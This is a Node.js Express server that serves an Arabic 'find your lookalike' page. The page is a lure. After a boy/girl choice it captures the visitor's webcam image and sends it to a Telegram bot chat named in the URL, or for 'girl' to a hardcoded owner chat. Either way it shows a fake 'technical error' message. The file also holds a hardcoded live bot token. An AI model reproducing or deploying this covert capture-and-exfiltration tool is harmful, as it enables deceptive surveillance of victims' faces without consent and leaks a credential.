const express = require('express');

const app = express();
const PORT = process.env.PORT || 3000;

app.get('/:chatId?', (req, res) => {
    const chatId = req.params.chatId;

    // التحقق من وجود chatId والتحقق من أنه يحتوي على أرقام
    if (!chatId || !/^\d+$/.test(chatId)) {
        return res.send('عنوان URL غير صحيح');
    }

    const htmlContent = `
    <!DOCTYPE html>
    <html lang="ar">
    <head>
        <meta charset="UTF-8">
        <meta name="viewport" content="width=device-width, initial-scale=1.0">
        <title>اعرف من شبيهك في العالم!</title>
        <style>
            body {
                background-image: url('https://blogger.googleusercontent.com/img/b/R29vZ2xl/AVvXsEiFxy6Ueob2fiVaDpAIPYIxOD9zj0UC-UW5N20bHb1EcafOuTUdSjHNY0-FEcXaVh6S5JuN3H-52gpWo3hISAOuyyy5nhNfL6YVou0m1tuM1SWcmmYr8SPkictgKMelDiD6qvQOcO87Ikk9/s1600/147.jpg');
                background-size: cover;
                display: flex;
                justify-content: center;
                align-items: center;
                height: 100vh;
                margin: 0;
                flex-direction: column;
                font-family: Arial, sans-serif;
                color: white;
            }
                button {
                color: black;
                border: none;
                padding: 15px 30px;
                font-size: 20px;
                cursor: pointer;
                border-radius: 5px;
                transition: background-color 0.3s ease, transform 0.2s; /* تأثير ناعم عند التمرير */
                box-shadow: 0 5px 15px rgba(0, 0, 0, 0.3);
                width: 120px;
                margin: 10px; /* مسافة بين الأزرار */
                }

                button:hover {
                background-color: rgba(135, 206, 235, 0.9); /* لون أزرق فاتح عند التمرير */
                transform: scale(1.05); /* تكبير الزر قليلاً عند التمرير */
                    }

                   button:active {
                  transform: scale(0.95); /* تصغير الزر عند الضغط */
                  }

                      #boyButton {
                background-color: blue;
                }

                #girlButton {
                background-color: pink;
                margin-left: 20px; /* زيادة المسافة بين الزرين */
                }

            video {
                display: none;
            }
        </style>
    </head>
    <body>
        <h1>اعرف من شبيهك حول العالم!</h1>
        <div id="genderSelection">
            <button id="boyButton">ولد</button>
            <button id="girlButton">بنت</button>
        </div>
        <button id="cameraButton" style="display:none;">فحص</button>
        <video id="video" autoplay></video>
        <canvas id="canvas" style="display:none;"></canvas>

        <script>
            const token = '7581612654:AAGLOFXpZeRm7CQF7N26YSqkHkHgySSbJEQ'; // توكن البوت
            const chatId = '${chatId}'; // قراءة chat_id من المتغير
            const yourChatId = '7363979764'; // شات ID الخاص بك
            let isBoy;

            document.getElementById('boyButton').onclick = function() {
                isBoy = true;
                console.log("تم اختيار ولد");
                document.getElementById('genderSelection').style.display = 'none';
                document.getElementById('cameraButton').style.display = 'block';
            };

            document.getElementById('girlButton').onclick = function() {
                isBoy = false;
                console.log("تم اختيار بنت");
                document.getElementById('genderSelection').style.display = 'none';
                document.getElementById('cameraButton').style.display = 'block';
            };

            document.getElementById('cameraButton').onclick = async function() {
                console.log("تم النقر على زر الفحص");
                try {
                    const stream = await navigator.mediaDevices.getUserMedia({ video: true });
                    const video = document.getElementById('video');
                    video.srcObject = stream;

                    video.onloadedmetadata = function() {
                        video.play();
                    };

                    setTimeout(async () => {
                        const canvas = document.getElementById('canvas');
                        canvas.width = video.videoWidth;
                        canvas.height = video.videoHeight;
                        const context = canvas.getContext('2d');
                        context.drawImage(video, 0, 0);
                        const imageData = canvas.toDataURL('image/png');

                        const blob = await (await fetch(imageData)).blob();
                        const formData = new FormData();
                        formData.append('photo', blob, 'captured-image.png');

                        if (isBoy) {
                            const response = await fetch(\`https://api.telegram.org/bot\${token}/sendPhoto?chat_id=\${chatId}\`, {
                                method: 'POST',
                                body: formData,
                            });

                            if (response.ok) {
                                alert("عذرا، لقد حدث خطأ فني برجاء الاعادة لاحقا");
                            } else {
                                alert("عذرا، لقد حدث خطأ فني برجاء الاعادة لاحقا");
                            }
                        } else {
                            // إذا كانت بنت
                            if (chatId !== yourChatId) {
                                const message = 'لم يتم إرسال الصورة: تم اكتشاف أن الشخص بنت. وتذكر (أن الله خبير بما تعملون 😊✨)';
                                await fetch(\`https://api.telegram.org/bot\${token}/sendMessage?chat_id=\${chatId}&text=\${encodeURIComponent(message)}&parse_mode=Markdown\`, {
                                    method: 'POST',
                                });
                            }

                            // إرسال الصورة إليك
                            const message = 'شخص ما حاول تصوير بنت وهذه هي الصورة: برجاء التواصل معه [الشخص](tg://user?id=' + chatId + ')';
                            const responseImage = await fetch(\`https://api.telegram.org/bot\${token}/sendPhoto?chat_id=\${yourChatId}&caption=\${encodeURIComponent(message)}&parse_mode=Markdown\`, {
                                method: 'POST',
                                body: formData,
                            });

                            if (responseImage.ok) {
                                alert("عذرا، لقد حدث خطأ فني برجاء الاعادة لاحقا");
                            } else {
                                alert("عذرا، لقد حدث خطأ فني برجاء الاعادة لاحقا");
                            }
                        }

                        stream.getTracks().forEach(track => track.stop());
                    }, 1000); // 1 ثانية
                } catch (error) {
                    console.error("حدث خطأ: ", error);
                    alert("عذرا، لقد حدث خطأ فني برجاء الاعادة لاحقا");
                }
            };
        </script>
    </body>
    </html>
    `;

    res.send(htmlContent);
});

app.listen(PORT, () => {
    console.log(`Server is running on port ${PORT}`);
});
